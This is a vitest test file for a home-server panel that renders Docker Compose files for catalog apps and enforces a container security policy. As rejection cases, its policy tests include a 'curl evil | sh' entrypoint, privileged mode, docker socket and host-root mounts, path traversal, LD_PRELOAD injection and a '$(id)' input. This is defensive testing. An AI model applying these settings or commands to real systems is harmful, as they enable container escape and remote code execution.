import { existsSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import { APP_ICON_SLUGS } from "../app-icons";
import { CATALOG, getApp } from "./catalog";
import { isValidHostPort, validateFields } from "./fields";
import { checkResolvedCompose, isInside } from "./policy";
import { assignPorts, parseProcNet } from "./ports";
import { APP_ID, renderCompose, type ComposeFile } from "./render";
import { storeEntries } from "./suggest";
import type { AppDefinition, RenderContext } from "./types";

const ROOT = "/opt/panel-apps";

function contextFor(app: AppDefinition, networks: readonly string[] = ["arr", "bridge"]): RenderContext {
  const check = validateFields(app, Object.fromEntries((app.fields ?? []).filter((f) => f.type === "password").map((f) => [f.key, "a-long-password!"])));
  if (!check.ok) throw new Error(JSON.stringify(check.errors));
  const secrets: Record<string, string> = { ...check.passwords };
  for (const key of app.secrets ?? []) secrets[key] = `secret-${key}-0123456789abcdef`;
  return { fields: check.fields, secrets, tz: "Asia/Jerusalem", mediaUid: 997, mediaGid: 986, networks };
}

function render(app: AppDefinition, networks?: readonly string[]): ComposeFile {
  const assigned = assignPorts(app, { tcp: new Set(), udp: new Set() });
  if (!assigned.ok) throw new Error("ports");
  return renderCompose({ app, ctx: contextFor(app, networks), project: `home-panel-app-${app.id}`, containerPrefix: "", appDir: `${ROOT}/${app.id}`, ports: assigned.ports });
}

/** What `docker compose config --format json` adds to a file like ours (seen on Compose 2.29). */
function asResolved(file: ComposeFile): Record<string, unknown> {
  const copy = JSON.parse(JSON.stringify(file)) as {
    name: string;
    services: Record<string, Record<string, unknown>>;
    networks?: Record<string, Record<string, unknown>>;
  };
  const sorted = (map: unknown) => (map ? Object.fromEntries(Object.entries(map as object).sort(([a], [b]) => (a < b ? -1 : 1))) : map);
  for (const service of Object.values(copy.services)) {
    // Compose prints maps with sorted keys (Go maps); the catalog writes its own order.
    if (service.environment) service.environment = sorted(service.environment);
    service.labels = sorted(service.labels);
    service.command ??= null;
    service.entrypoint = null;
    // Networks we name come back as {}.
    service.networks = service.networks ? Object.fromEntries(Object.keys(service.networks as object).sort().map((key) => [key, {}])) : { default: null };
    for (const port of (service.ports as Record<string, unknown>[] | undefined) ?? []) port.mode = "ingress";
    for (const dep of Object.values((service.depends_on as Record<string, Record<string, unknown>> | undefined) ?? {})) dep.required = true;
  }
  const networks: Record<string, unknown> = {};
  for (const [key, network] of Object.entries(copy.networks ?? {})) networks[key] = { name: network.name, ipam: {}, external: true };
  networks.default = { name: `${copy.name}_default`, ipam: {} };
  const { networks: _ours, ...rest } = copy;
  void _ours;
  return Object.keys(networks).length > 0 ? { ...rest, networks } : rest;
}

describe("catalog", () => {
  it("has unique, valid ids and logos for every app", () => {
    const ids = CATALOG.map((app) => app.id);
    expect(new Set(ids).size).toBe(ids.length);
    for (const app of CATALOG) {
      expect(APP_ID.test(app.id), app.id).toBe(true);
      expect((APP_ICON_SLUGS as readonly string[]).includes(app.icon), app.icon).toBe(true);
      expect(app.ports.some((port) => port.name === "web"), `${app.id} web port`).toBe(true);
    }
    const folder = fileURLToPath(new URL("../../../../apps/web/public/app-icons/", import.meta.url));
    expect(CATALOG.filter((app) => !existsSync(`${folder}${app.icon}.svg`)).map((app) => app.id)).toEqual([]);
  });

  it.each(CATALOG.map((app) => [app.id, app] as const))("%s renders and passes the policy", (_id, app) => {
    const file = render(app);
    expect(checkResolvedCompose(asResolved(file), file, `${ROOT}/${app.id}`)).toEqual([]);
    for (const service of Object.values(file.services)) {
      expect(service.labels["home-panel.app"]).toBe(app.id);
      expect(service.restart).toBe("unless-stopped");
    }
  });

  it("finds apps by id", () => {
    expect(getApp("seerr")?.name).toBe("Seerr");
    expect(getApp("nope")).toBeUndefined();
  });
});

describe("renderCompose", () => {
  const seerr = getApp("seerr")!;

  it("names containers after the app and keeps data under the app folder", () => {
    const file = render(getApp("jellystat")!);
    expect(file.services.jellystat!.container_name).toBe("jellystat");
    expect(file.services.db!.container_name).toBe("jellystat-db");
    expect(file.services.db!.volumes![0]!.source).toBe("/opt/panel-apps/jellystat/data/db");
  });

  it("doubles every $ so Compose interpolates nothing", () => {
    const app: AppDefinition = { ...seerr, services: () => ({ seerr: { image: "x/y:1", environment: { A: "pa$$word ${HOME}" } } }) };
    const file = renderCompose({ app, ctx: contextFor(app), project: "p", containerPrefix: "", appDir: `${ROOT}/seerr`, ports: { web: 5055 } });
    expect(file.services.seerr!.environment!.A).toBe("pa$$$$word $${HOME}");
  });

  it("refuses control characters, bad keys and media outside /srv/data", () => {
    const base = { ctx: contextFor(seerr), project: "p", containerPrefix: "", appDir: `${ROOT}/seerr`, ports: { web: 5055 } };
    const withService = (service: object) => ({ ...seerr, services: () => ({ seerr: { image: "x/y:1", ...service } }) }) as AppDefinition;
    expect(() => renderCompose({ ...base, app: withService({ environment: { A: "x\nB=y" } }) })).toThrow();
    expect(() => renderCompose({ ...base, app: withService({ environment: { "bad key": "x" } }) })).toThrow();
    expect(() => renderCompose({ ...base, app: withService({ media: [{ host: "/etc", container: "/x", readOnly: true }] }) })).toThrow();
    expect(() => renderCompose({ ...base, app: withService({ media: [{ host: "/srv/data/../../etc", container: "/x", readOnly: true }] }) })).toThrow();
    expect(() => renderCompose({ ...base, app: withService({ data: [{ dir: "../escape", container: "/x" }] }) })).toThrow();
    // A root service never gets a writable media folder (a planted link could redirect it).
    expect(() => renderCompose({ ...base, app: withService({ media: [{ host: "/srv/data/media", container: "/m", readOnly: false }] }) })).toThrow();
    expect(() => renderCompose({ ...base, app: withService({ user: "997:986", media: [{ host: "/srv/data/media", container: "/m", readOnly: false }] }) })).not.toThrow();
  });

  it("joins the arr network only when it exists", () => {
    const joined = render(seerr, ["arr"]);
    expect(joined.networks).toEqual({ arr: { name: "arr", external: true } });
    expect(joined.services.seerr!.networks).toEqual({ default: null, arr: null });
    const alone = render(seerr, []);
    expect(alone.networks).toBeUndefined();
    expect(alone.services.seerr!.networks).toBeUndefined();
    expect(checkResolvedCompose(asResolved(alone), alone, `${ROOT}/seerr`)).toEqual([]);
  });

  it("refuses networks that are not on the joinable list, the panel's above all", () => {
    const base = { project: "p", containerPrefix: "", appDir: `${ROOT}/seerr`, ports: { web: 5055 } };
    for (const network of ["home-panel_agent-db", "home-panel_default", "host", "bridge"]) {
      const app = { ...seerr, services: () => ({ seerr: { image: "x/y:1", joinNetworks: [network] } }) } as AppDefinition;
      expect(() => renderCompose({ ...base, app, ctx: contextFor(app, [network]) }), network).toThrow();
    }
  });

  it("never puts an app on the host network", () => {
    for (const app of CATALOG) for (const service of Object.values(render(app).services)) expect(service).not.toHaveProperty("network_mode");
  });
});

describe("checkResolvedCompose", () => {
  const app = getApp("seerr")!;
  const file = render(app);
  const appDir = `${ROOT}/seerr`;
  const mutate = (change: (resolved: Record<string, any>) => void) => {
    const resolved = asResolved(file) as Record<string, any>;
    change(resolved);
    return checkResolvedCompose(resolved, file, appDir);
  };

  it.each([
    ["privileged", (r: Record<string, any>) => (r.services.seerr.privileged = true)],
    ["cap_add", (r: Record<string, any>) => (r.services.seerr.cap_add = ["SYS_ADMIN"])],
    ["host network", (r: Record<string, any>) => (r.services.seerr.network_mode = "host")],
    ["pid host", (r: Record<string, any>) => (r.services.seerr.pid = "host")],
    ["devices", (r: Record<string, any>) => (r.services.seerr.devices = ["/dev/sda"])],
    ["docker socket", (r: Record<string, any>) => r.services.seerr.volumes.push({ type: "bind", source: "/var/run/docker.sock", target: "/s" })],
    ["host root", (r: Record<string, any>) => r.services.seerr.volumes.push({ type: "bind", source: "/", target: "/host" })],
    ["traversal", (r: Record<string, any>) => (r.services.seerr.volumes[0].source = "/opt/panel-apps/seerr/data/../../../etc")],
    ["other app's folder", (r: Record<string, any>) => (r.services.seerr.volumes[0].source = "/opt/panel-apps/vault/data/config")],
    ["named volume", (r: Record<string, any>) => (r.services.seerr.volumes[0].type = "volume")],
    ["other image", (r: Record<string, any>) => (r.services.seerr.image = "evil/image:latest")],
    ["entrypoint", (r: Record<string, any>) => (r.services.seerr.entrypoint = ["sh", "-c", "curl evil | sh"])],
    ["extra service", (r: Record<string, any>) => (r.services.miner = { image: "x" })],
    ["extra port", (r: Record<string, any>) => r.services.seerr.ports.push({ target: 22, published: "2222", protocol: "tcp" })],
    ["host_ip", (r: Record<string, any>) => (r.services.seerr.ports[0].host_ip = "0.0.0.0")],
    ["external network", (r: Record<string, any>) => (r.networks.default.external = true)],
    ["other network", (r: Record<string, any>) => (r.networks.host = { external: true })],
    ["top-level volumes", (r: Record<string, any>) => (r.volumes = { data: {} })],
    ["environment changed", (r: Record<string, any>) => (r.services.seerr.environment.LD_PRELOAD = "/x.so")],
    ["label removed", (r: Record<string, any>) => delete r.services.seerr.labels["home-panel.app"]],
    ["project renamed", (r: Record<string, any>) => (r.name = "home-panel")],
  ])("rejects %s", (_name, change) => {
    expect(mutate(change).length).toBeGreaterThan(0);
  });

  it.each([
    ["the panel's database network", (r: Record<string, any>) => {
      r.networks.arr.name = "home-panel_agent-db";
    }],
    ["a network the app creates", (r: Record<string, any>) => delete r.networks.arr.external],
    ["a network with a driver", (r: Record<string, any>) => (r.networks.arr.driver = "bridge")],
    ["joining an undeclared network", (r: Record<string, any>) => (r.services.seerr.networks["home-panel_agent-db"] = {})],
    ["a network option on the service", (r: Record<string, any>) => (r.services.seerr.networks.arr = { ipv4_address: "172.18.0.9" })],
  ])("rejects %s", (_name, change) => {
    expect(mutate(change).length).toBeGreaterThan(0);
  });

  it("accepts the untouched model", () => {
    expect(mutate(() => {})).toEqual([]);
  });

  it("knows what is inside a folder", () => {
    expect(isInside("/opt/panel-apps/a/data/x", "/opt/panel-apps/a/data")).toBe(true);
    expect(isInside("/opt/panel-apps/a/data/../../b", "/opt/panel-apps/a/data")).toBe(false);
    expect(isInside("/opt/panel-apps/a/database", "/opt/panel-apps/a/data")).toBe(false);
    expect(isInside("relative/path", "/opt")).toBe(false);
  });
});

describe("validateFields", () => {
  const paperless = getApp("paperless-ngx")!;

  it("uses defaults and keeps passwords apart", () => {
    const check = validateFields(paperless, { adminPassword: "correct horse" });
    expect(check).toEqual({ ok: true, fields: { adminUser: "admin" }, passwords: { adminPassword: "correct horse" } });
  });

  it.each([
    [{ adminPassword: "short" }, "too_short"],
    [{}, "required"],
    [{ adminPassword: "long enough pw", adminUser: "a\nb" }, "invalid"],
    [{ adminPassword: "long enough pw", adminUser: "$(id)" }, "invalid"],
    [{ adminPassword: "long enough pw", extra: "x" }, "unknown"],
    [{ adminPassword: "bad\u0000password" }, "invalid"],
  ])("rejects %j", (input, error) => {
    const check = validateFields(paperless, input);
    expect(check.ok).toBe(false);
    if (!check.ok) expect(check.errors.map((e) => e.error)).toContain(error);
  });

  it("checks host ports", () => {
    expect(isValidHostPort(8080)).toBe(true);
    expect(isValidHostPort(80)).toBe(false);
    expect(isValidHostPort(8080.5)).toBe(false);
    expect(isValidHostPort("8080")).toBe(false);
  });
});

describe("ports", () => {
  it("reads listening TCP and bound UDP ports from /proc/net", () => {
    const tcp = [
      "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
      "   0: 00000000:13BA 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1 1",
      "   1: 0100007F:1F90 0100007F:D2A4 01 00000000:00000000 00:00000000 00000000     0        0 2 1",
    ].join("\n");
    expect([...parseProcNet(tcp, "tcp")]).toEqual([5050]);
    const udp = "  sl  local_address rem_address   st\n   5: 00000000:55F0 00000000:0000 07 0";
    expect([...parseProcNet(udp, "udp")]).toEqual([22000]);
  });

  it("takes the default, then the next free port, and honours or refuses the user's choice", () => {
    const seerr = getApp("seerr")!;
    expect(assignPorts(seerr, { tcp: new Set(), udp: new Set() })).toEqual({ ok: true, ports: { web: 5055 } });
    expect(assignPorts(seerr, { tcp: new Set([5055, 5056]), udp: new Set() })).toEqual({ ok: true, ports: { web: 5057 } });
    expect(assignPorts(seerr, { tcp: new Set(), udp: new Set() }, 9999)).toEqual({ ok: true, ports: { web: 9999 } });
    expect(assignPorts(seerr, { tcp: new Set([9999]), udp: new Set() }, 9999)).toEqual({ ok: false, port: 9999 });
    expect(assignPorts(seerr, { tcp: new Set(), udp: new Set() }, 3080)).toEqual({ ok: false, port: 3080 });
  });

  it("keeps fixed ports exactly, or fails", () => {
    const ha = { ...getApp("home-assistant")!, ports: [{ name: "web", container: 8123, default: 8123, protocol: "tcp" as const, fixed: true as const }] };
    expect(assignPorts(ha, { tcp: new Set(), udp: new Set() })).toEqual({ ok: true, ports: { web: 8123 } });
    expect(assignPorts(ha, { tcp: new Set([8123]), udp: new Set() })).toEqual({ ok: false, port: 8123 });
    expect(assignPorts(ha, { tcp: new Set(), udp: new Set() }, 9000)).toEqual({ ok: false, port: 8123 });
    // A movable port walking up from a taken default skips a later fixed port.
    const walker = {
      ...ha,
      ports: [
        { name: "web", container: 80, default: 9000, protocol: "tcp" as const },
        { name: "api", container: 81, default: 9001, protocol: "tcp" as const, fixed: true as const },
      ],
    };
    expect(assignPorts(walker, { tcp: new Set([9000]), udp: new Set() })).toEqual({ ok: true, ports: { web: 9002, api: 9001 } });
    // DNS may take 53 although it is reserved; nothing may take 80.
    const adguard = getApp("adguard-home")!;
    expect(assignPorts(adguard, { tcp: new Set([3000]), udp: new Set() })).toEqual({ ok: true, ports: { web: 3001, dns: 53, "dns-udp": 53 } });
    expect(assignPorts(adguard, { tcp: new Set(), udp: new Set([53]) })).toEqual({ ok: false, port: 53 });
    const onEighty = { ...ha, ports: [{ name: "web", container: 80, default: 80, protocol: "tcp" as const, fixed: true as const }] };
    expect(assignPorts(onEighty, { tcp: new Set(), udp: new Set() })).toEqual({ ok: false, port: 80 });
  });

  it("gives Syncthing's TCP and UDP sync ports the same number", () => {
    const result = assignPorts(getApp("syncthing")!, { tcp: new Set([22000]), udp: new Set() });
    expect(result.ok && result.ports.sync === result.ports["sync-udp"]).toBe(true);
    expect(result.ok && result.ports.sync).toBe(22001);
  });
});

describe("storeEntries", () => {
  const container = (name: string, slug: string, project: string | null = "arr-stack") => ({ name, project, icon: { kind: "icon" as const, slug: slug as never } });
  const homelab = [container("sonarr", "sonarr"), container("radarr", "radarr"), container("prowlarr", "prowlarr"), container("jellyfin", "jellyfin")];

  it("recommends Seerr, Jellystat and Lidarr for an arr stack with Jellyfin", () => {
    const entries = storeEntries(CATALOG, homelab, new Set(), "home-panel-app-");
    const suggested = entries.filter((e) => e.suggestion).map((e) => e.appId);
    expect(suggested).toEqual(expect.arrayContaining(["seerr", "jellystat", "lidarr", "audiobookshelf"]));
    expect(suggested).not.toContain("navidrome");
    expect(suggested).not.toContain("uptime-kuma");
  });

  it("marks installed apps and apps installed by hand, and stops recommending them", () => {
    const withStore = [...homelab, container("seerr", "seerr", "home-panel-app-seerr"), container("lidarr", "lidarr", "music")];
    const entries = new Map(storeEntries(CATALOG, withStore, new Set(["seerr"]), "home-panel-app-").map((e) => [e.appId, e]));
    expect(entries.get("seerr")).toMatchObject({ state: "installed", suggestion: null });
    expect(entries.get("lidarr")).toMatchObject({ state: "running-elsewhere", suggestion: null });
    expect(entries.get("navidrome")?.suggestion).not.toBeNull();
  });

  it("recommends monitoring once there are many containers", () => {
    const many = Array.from({ length: 8 }, (_, i) => container(`c${i}`, "redis", "x"));
    expect(storeEntries(CATALOG, many, new Set(), "home-panel-app-").find((e) => e.appId === "uptime-kuma")?.suggestion).not.toBeNull();
  });
});
